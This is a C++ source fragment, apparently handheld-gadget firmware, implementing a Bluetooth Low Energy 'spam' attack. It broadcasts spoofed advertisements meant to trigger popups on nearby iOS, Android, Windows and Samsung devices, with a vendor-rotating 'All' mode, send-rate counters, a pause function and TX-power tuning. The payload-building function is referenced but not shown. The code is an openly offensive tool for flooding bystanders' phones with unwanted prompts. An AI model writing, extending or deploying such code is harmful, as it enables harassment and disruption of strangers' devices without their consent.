// popup system gets hit steadily over a session instead of leaving that to
// chance.
static int gAllRotation = 0;

static SpamOS nextAllVendor() {
    static const SpamOS order[4] = {SpamOS::iOS, SpamOS::Android, SpamOS::Windows, SpamOS::Samsung};
    SpamOS os = order[gAllRotation % 4];
    gAllRotation++;
    return os;
}

// Session-end recap: what actually got broadcast, replacing the old plain
// "Stopped" stripe with numbers worth reading after a run - especially the
// per-vendor split in All mode, which is the only way to see at a glance that
// a session actually covered every OS rather than just one that got lucky.
static void drawSpamSummary(uint32_t sent, uint32_t failed, uint32_t elapsedMs,
                            const uint32_t tally[4], bool showTally) {
    drawMainBorder();
    tft.fillRoundRect(6, 20, WIDTH - 12, HEIGHT - 26, 6, BGCOLOR);
    tft.setTextColor(FGCOLOR, BGCOLOR);
    tft.setTextSize(FP);
    tft.drawCentreString("Session Summary", WIDTH / 2, 26, SMOOTH_FONT);
    tft.drawFastHLine(12, 40, WIDTH - 24, blend565(BGCOLOR, FGCOLOR, 60));

    float secs = elapsedMs / 1000.0f;
    float rate = secs > 0 ? sent / secs : 0;

    int y = 48;
    tft.setCursor(12, y); tft.printf("Sent: %lu", (unsigned long)sent); y += 13;
    if (failed > 0) {
        tft.setTextColor(TFT_RED, BGCOLOR);
        tft.setCursor(12, y); tft.printf("Failed: %lu", (unsigned long)failed);
        tft.setTextColor(FGCOLOR, BGCOLOR);
        y += 13;
    }
    tft.setCursor(12, y); tft.printf("Time: %.1fs  Avg: %.1f/s", secs, rate); y += 13;

    if (showTally) {
        y += 3;
        tft.setTextColor(blend565(BGCOLOR, FGCOLOR, 150), BGCOLOR);
        tft.setCursor(12, y); tft.printf("iOS %lu   Android %lu", (unsigned long)tally[0], (unsigned long)tally[1]); y += 13;
        tft.setCursor(12, y); tft.printf("Win %lu   Samsung %lu", (unsigned long)tally[2], (unsigned long)tally[3]);
    }
}

static void spamLoop(SpamOS os, const char* label) {
    drawMainBorder();
    uint16_t col = osColor(os);
    tft.fillRoundRect(WIDTH / 2 - 40, 30, 80, 18, 9, col);
    tft.setTextColor(BGCOLOR, col);
    tft.setTextSize(FP);
    tft.drawCentreString(label, WIDTH / 2, 35, SMOOTH_FONT);

    feedActivity();
    randomSeed(micros());
    bleSpamStart();
    if (os == SpamOS::All) gAllRotation = 0; // start every All session on iOS for predictability

    uint32_t count = 0;
    uint32_t failCount = 0;
    uint32_t countAtLastTick = 0;
    uint32_t lastRateCalc = millis();
    uint32_t rate = 0;
    uint32_t lastDraw = 0;
    uint32_t vendorTally[4] = {0, 0, 0, 0}; // iOS, Android, Windows, Samsung - only shown for All
    String lastLabel;
    uint32_t startMs = millis();

    bool paused = false;
    uint32_t pauseStartMs = 0;
    bool pauseBannerDrawn = false;
    uint32_t dwellMs = dwellMsFor(gSpeed);

    while (true) {
        checkScreenTimeout();
        if (checkEscPress() || checkPrevPress()) {
            if (consumeWakePress()) continue;
            resetComboState();
            break;
        }

        // Hold Sel to freeze the session (stats/timer included) without
        // losing it - lets you glance at a phone's notification shade mid-run
        // and come back to the same counters instead of having to restart.
        if (checkSelHold()) {
            paused = !paused;
            if (paused) {
                pauseStartMs = millis();
                pAdvertising->stop();
                pauseBannerDrawn = false;
            } else {
                lastRateCalc += millis() - pauseStartMs; // don't count the pause as dead airtime
            }
        }

        if (paused) {
            if (!pauseBannerDrawn) {
                pauseBannerDrawn = true;
                tft.fillRect(6, 56, WIDTH - 12, 30, BGCOLOR);
                tft.setTextColor(FGCOLOR, BGCOLOR);
                tft.setCursor(6, 58);  tft.print("PAUSED");
                tft.setCursor(6, 72);  tft.print("Hold SEL to resume");
            }
            drawComboProgressBar();
            delay(20);
            continue;
        }

        SpamOS actualOs = (os == SpamOS::All) ? nextAllVendor() : os;
        String label2;
        NimBLEAdvertisementData adv = buildPayloadFor(actualOs, label2);
        // Only count what the controller actually accepted - see the comment
        // on advertiseOnce()'s interval for why this distinction matters: a
        // rejected start() used to be indistinguishable from a real send.
        if (advertiseOnce(adv, dwellMs)) {
            count++;
            vendorTally[(int)actualOs]++;
            lastLabel = label2;
        } else {
            failCount++;
        }

        uint32_t now = millis();
        if (now - lastRateCalc >= 1000) {
            rate = count - countAtLastTick;
            countAtLastTick = count;
            lastRateCalc = now;
        }

        if (now - lastDraw >= 150) {
            lastDraw = now;
            tft.fillRect(6, 56, WIDTH - 12, 30, BGCOLOR);
            tft.setTextColor(FGCOLOR, BGCOLOR);
            tft.setCursor(6, 58);
            tft.printf("Sent: %lu", (unsigned long)count);
            tft.setCursor(6, 72);
            if (failCount > 0) {
                tft.setTextColor(TFT_RED, BGCOLOR);
                tft.printf("Failed: %lu", (unsigned long)failCount);
                tft.setTextColor(FGCOLOR, BGCOLOR);
            } else {
                tft.printf("Rate: %lu pkt/s", (unsigned long)rate);
            }
            // What actually just went out - otherwise this screen never
            // reveals what's being broadcast, which made it hard to tell the
            // spam was actually varied rather than stuck on one payload.
            tft.fillRect(6, 86, WIDTH - 12, 12, BGCOLOR);
            tft.setTextColor(blend565(BGCOLOR, FGCOLOR, 150), BGCOLOR);
            tft.setCursor(6, 86);
            tft.print(truncateText(lastLabel, (WIDTH - 20) / (LW * FP)));
            drawSpamPulse(WIDTH - 14, 62, now);
        }

        drawComboProgressBar();
    }

    uint32_t elapsedMs = millis() - startMs;
    bleSpamStop();
    drawSpamSummary(count, failCount, elapsedMs, vendorTally, os == SpamOS::All);
    delay(2000);
}

// ---------------------------------------------------------------------------
// OS picker - a custom icon-based screen instead of a plain text list, since
// there are only 4 fixed choices and each deserves a recognizable glyph.
// ---------------------------------------------------------------------------
static void drawAppleIcon(TFT_eSPI &gfx, int cx, int cy, uint16_t color) {
    gfx.fillCircle(cx - 9, cy, 13, color);
    gfx.fillCircle(cx + 9, cy, 13, color);
    gfx.fillRect(cx - 9, cy - 13, 18, 13, color);
    gfx.fillCircle(cx + 13, cy - 7, 7, BGCOLOR); // bite notch
    gfx.fillTriangle(cx - 2, cy - 19, cx + 6, cy - 25, cx + 3, cy - 13, color); // leaf
}

static void drawAndroidIcon(TFT_eSPI &gfx, int cx, int cy, uint16_t color) {
    int domeCy = cy - 6;
    gfx.fillCircle(cx, domeCy, 13, color);
    gfx.fillRect(cx - 13, domeCy, 26, 13, BGCOLOR); // flatten the bottom -> dome
    gfx.fillRect(cx - 13, domeCy, 26, 20, color);   // body, flush with the dome
    gfx.drawLine(cx - 7, domeCy - 11, cx - 11, domeCy - 19, color);
    gfx.drawLine(cx + 7, domeCy - 11, cx + 11, domeCy - 19, color);
    gfx.fillCircle(cx - 5, domeCy - 2, 2, BGCOLOR);
    gfx.fillCircle(cx + 5, domeCy - 2, 2, BGCOLOR);
    gfx.fillRect(cx - 10, domeCy + 20, 5, 6, color);
    gfx.fillRect(cx + 5, domeCy + 20, 5, 6, color);
}

static void drawWindowsIcon(TFT_eSPI &gfx, int cx, int cy, uint16_t color) {
    const int s = 14, gap = 3;
    gfx.fillRect(cx - s - gap / 2, cy - s - gap / 2, s, s, color);
    gfx.fillRect(cx + gap / 2,     cy - s - gap / 2, s, s, color);
    gfx.fillRect(cx - s - gap / 2, cy + gap / 2,     s, s, color);
    gfx.fillRect(cx + gap / 2,     cy + gap / 2,     s, s, color);
}

static void drawSamsungIcon(TFT_eSPI &gfx, int cx, int cy, uint16_t color) {
    gfx.fillRoundRect(cx - 10, cy - 16, 20, 32, 4, color); // phone body
    gfx.fillRect(cx - 6, cy - 12, 12, 20, BGCOLOR);        // screen cutout
    gfx.fillCircle(cx, cy + 12, 2, BGCOLOR);               // home button cutout
}

// A dashed ring (4 gapped quarter-arcs, single accent color) - reads as
// "everything at once" without borrowing per-OS colors that clash with
// whatever theme is active.
static void drawAllIcon(TFT_eSPI &gfx, int cx, int cy, uint16_t color) {
    const int gap = 10;
    gfx.drawArc(cx, cy, 18, 9, 0 + gap,   90 - gap,  color, BGCOLOR);
    gfx.drawArc(cx, cy, 18, 9, 90 + gap,  180 - gap, color, BGCOLOR);
    gfx.drawArc(cx, cy, 18, 9, 180 + gap, 270 - gap, color, BGCOLOR);
    gfx.drawArc(cx, cy, 18, 9, 270 + gap, 360 - gap, color, BGCOLOR);
}

// Speedometer glyph for the "Speed" settings row: half-ring gauge + needle.
static void drawSpeedIcon(TFT_eSPI &gfx, int cx, int cy, uint16_t color) {
    gfx.drawArc(cx, cy + 6, 17, 8, 180, 360, color, BGCOLOR);
    gfx.drawLine(cx, cy + 6, cx + 12, cy - 9, color);
    gfx.drawLine(cx, cy + 6, cx + 13, cy - 6, color);
    gfx.fillCircle(cx, cy + 6, 3, color);
}

// Lightning-bolt glyph for the "TX Power" settings row.
static void drawPowerIcon(TFT_eSPI &gfx, int cx, int cy, uint16_t color) {
    gfx.fillTriangle(cx + 7, cy - 18, cx - 9, cy + 3, cx + 1, cy + 3, color);
    gfx.fillTriangle(cx + 1, cy + 3, cx - 7, cy + 18, cx + 9, cy - 1, color);
}

static void drawOSIcon(TFT_eSPI &gfx, SpamOS os, int cx, int cy, uint16_t color) {
    switch (os) {
        case SpamOS::iOS:     drawAppleIcon(gfx, cx, cy, color);   break;
        case SpamOS::Android: drawAndroidIcon(gfx, cx, cy, color); break;
        case SpamOS::Windows: drawWindowsIcon(gfx, cx, cy, color); break;
        case SpamOS::Samsung: drawSamsungIcon(gfx, cx, cy, color); break;
        case SpamOS::All:     drawAllIcon(gfx, cx, cy, color);     break;
    }
}

void bleSpamMenu() {
    drawMainBorder();

    TFT_eSprite spr = TFT_eSprite(&tft);
    spr.setColorDepth(16);
    bool hasSprite = spr.createSprite(WIDTH, 128 - 26) != nullptr;

    constexpr int osCount = 5;
    static const SpamOS osList[osCount] = {SpamOS::iOS, SpamOS::Android, SpamOS::Windows, SpamOS::Samsung, SpamOS::All};
    static const char* osLabel[osCount] = {"iOS", "Android", "Windows", "Samsung", "All"};
    // Two extra rows appended after the OS choices: Speed and TX Power. Sel on
    // these cycles the value in place instead of launching a spam session -
    // lets a session that isn't landing popups be retuned right here without
    // digging through a separate settings screen.
    constexpr int settingsCount = 2;
    constexpr int totalCount = osCount + settingsCount;
    int selected = 0;

    feedActivity();
    bool redraw = true;

    while (true) {
        checkScreenTimeout();

        if (checkEscPress()) {
            if (consumeWakePress()) continue;
            resetComboState();
            break;
        }

        bool prev = checkPrevPress();
        bool next = checkNextPress();
        bool sel  = checkSelPress();
        if ((prev || next || sel) && consumeWakePress()) continue;

        if (prev) { selected = (selected == 0) ? totalCount - 1 : selected - 1; redraw = true; }
        if (next) { selected = (selected + 1) % totalCount; redraw = true; }
        if (sel) {
            if (selected < osCount) {
                spamLoop(osList[selected], osLabel[selected]);
                drawMainBorder(); // spamLoop shares this chrome row; redraw it fresh on return
            } else if (selected == osCount) {
                gSpeed = (SpamSpeed)(((int)gSpeed + 1) % 3);
            } else {
                gPower = (SpamPower)(((int)gPower + 1) % 3);
            }
            redraw = true;
        }

        if (redraw && hasSprite) {
            redraw = false;
            uint16_t col = FGCOLOR; // one accent throughout, whatever the active theme is
            const int cx = WIDTH / 2;

            // Minimalist: icon + current value, nothing else - no card
            // border, no tagline, no page dots. Next/Prev already shows the
            // label change, so that extra chrome wasn't adding information,
            // just noise.
            spr.fillSprite(BGCOLOR);

            String rowLabel;
            if (selected < osCount) {
                drawOSIcon(spr, osList[selected], cx, 42, col);
                rowLabel = osLabel[selected];
            } else if (selected == osCount) {
                drawSpeedIcon(spr, cx, 42, col);
                rowLabel = String("Speed: ") + speedLabel(gSpeed);
            } else {
                drawPowerIcon(spr, cx, 42, col);
                rowLabel = String("Power: ") + powerLabel(gPower);
            }

            spr.setTextSize(FP);
            spr.setTextColor(col, BGCOLOR);
            spr.drawCentreString(rowLabel, cx, 80, SMOOTH_FONT);
            int labelW = rowLabel.length() * LW;
            spr.drawFastHLine(cx - labelW / 2, 90, labelW, col);

            spr.pushSprite(0, 26);
        }

        drawComboProgressBar();
        delay(20);
    }

    if (hasSprite) spr.deleteSprite();
}
